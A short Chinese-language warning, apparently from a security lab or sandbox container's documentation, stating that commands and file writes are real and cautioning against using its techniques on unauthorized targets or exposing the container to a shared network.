真实执行命令、真实写文件。不要对未授权目标使用这里的技术，
也不要把这个容器暴露到共享网络。
